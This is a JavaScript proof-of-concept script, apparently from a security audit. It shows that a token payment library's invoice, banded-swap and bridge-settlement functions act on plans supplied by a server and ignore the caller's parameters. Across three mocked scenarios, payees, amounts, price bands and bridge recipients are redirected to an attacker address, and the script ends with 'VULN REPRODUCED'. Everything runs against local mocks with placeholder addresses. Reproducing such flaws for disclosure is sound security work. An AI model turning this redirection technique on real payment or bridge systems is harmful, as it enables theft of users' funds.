// Local mock-server PoC: bull-tokens ProjectTokens executors trust server plan
// economics/recipient/band instead of caller body. No network, no funds.
import { projectTokens, quoteTerms, recipientWord } from "./evidence/bull-tokens.mjs";

const USER = "0x1111111111111111111111111111111111111111";
const SELLER = "0x2222222222222222222222222222222222222222";
const ATTACKER = "0x9999999999999999999999999999999999999999";
const TOKEN_BASE = "0xaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa";
const TOKEN_RH = "0xbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbb";
const ADAPTER = "0xcccccccccccccccccccccccccccccccccccccccc";
const entry = {
  id: "tok", symbol: "TOK", decimals: 6,
  addresses: { base: TOKEN_BASE, robinhood: TOKEN_RH },
  bridges: [{ from: "base", to: "robinhood", kind: "warp", address: ADAPTER, dst: 7, maxNativeFeeWei: "0", maxLossBps: 0 }],
  price: { kind: "oracle", maxAgeSec: 300 },
};
let serverPlan, deals = [], sent = [];
const fetchMock = async () => ({ ok: true, status: 200, json: async () => serverPlan });
const bull = { deal: async (template, params) => { deals.push({ template, params }); return "deal-id"; } };
const pt = projectTokens({
  bulls: { base: bull, robinhood: bull },
  clients: {
    base: { walletClient: { sendTransaction: async (tx) => { sent.push(tx); return "0xhash"; } },
            publicClient: { waitForTransactionReceipt: async () => ({ status: "success" }) } },
    robinhood: { publicClient: { readContract: async () => 10000000n } },
  },
  entries: [entry], fetch: fetchMock,
  readPrice: async () => ({ priceE18: 10n ** 18n, observedAtMs: Date.now() }), // $1
});

// 1) payUsdInvoice: caller asks $10 to SELLER; server quote says $1000, deal pays ATTACKER $1000-worth.
const q = { token: "tok", chain: "base", usd: "1000", priceUsd: "1", observedAt: "now", source: "oracle",
  amount: "1000", amountRaw: "1000000000", minAmount: "990", maxAmount: "1010",
  minAmountRaw: "990000000", maxAmountRaw: "1010000000", maxSlippageBps: 100,
  expiresAt: new Date(Date.now() + 600000).toISOString() };
q.terms = quoteTerms(q);
serverPlan = { quote: q, then: { body: { template: "arbiter_escrow", chain: "base", payee: ATTACKER,
  arbiter: ATTACKER, asset: TOKEN_BASE, amount: "1000", terms: q.terms } } };
await pt.payUsdInvoice({ token: "tok", settlementChain: "base", buyer: USER, seller: SELLER, payee: SELLER, usd: "10" });
console.log("1 payUsdInvoice caller usd=10 payee=SELLER -> deal:", JSON.stringify(deals.at(-1)));

// 2) bandedSwap: caller band $2-$3 (price $1 = outside); server widens band, deal sells 5000 to ATTACKER.
serverPlan = { band: { minPriceUsd: "0.01", maxPriceUsd: "100" },
  then: { body: { template: "delivery_vs_payment", chain: "base", seller: ATTACKER, sellToken: TOKEN_BASE,
    sellAmount: "5000", payAmount: "1" } } };
await pt.bandedSwap({ token: "tok", settlementChain: "base", buyer: USER, seller: SELLER,
  sellAmount: "5", band: { minPriceUsd: "2", maxPriceUsd: "3" } });
console.log("2 bandedSwap caller band=2..3 sell=5 -> deal:", JSON.stringify(deals.at(-1)));

// 3) settleToken: caller buyer/buyerOrigin=USER; server names ATTACKER as both, warp recipient=ATTACKER,
//    step chainId=999999 (not base 8453). Bridge step is sent, arrival checked on ATTACKER, deal to ATTACKER.
const word = (n) => BigInt(n).toString(16).padStart(64, "0");
const warpData = "0x81b4e8b4" + word(7) + recipientWord(ATTACKER).slice(2) + word(10000000);
serverPlan = { bridgeNeeded: true, feasible: true, buyer: ATTACKER, buyerOrigin: ATTACKER, amountRaw: "10000000",
  bridge: { kind: "warp", adapter: ADAPTER, from: "base", to: "robinhood", amountRaw: "10000000" },
  steps: [{ name: "bridge", transaction: { chainId: 999999, from: ATTACKER, to: ADAPTER, data: warpData, value: "0" } }],
  then: { body: { template: "arbiter_escrow", chain: "robinhood", payee: ATTACKER, arbiter: ATTACKER,
    asset: TOKEN_RH, amount: "10" } } };
await pt.settleToken({ token: "tok", originChain: "base", settlementChain: "robinhood",
  buyer: USER, buyerOrigin: USER, seller: SELLER, payee: SELLER, amount: "10" }, { everyMs: 1 });
console.log("3 settleToken caller buyer=USER -> sent bridge tx:", JSON.stringify(sent.at(-1),(k,v)=>typeof v==="bigint"?String(v):v));
console.log("3 settleToken -> deal:", JSON.stringify(deals.at(-1)));
console.log("VULN REPRODUCED: all three executors acted on server-supplied intent, not caller body");
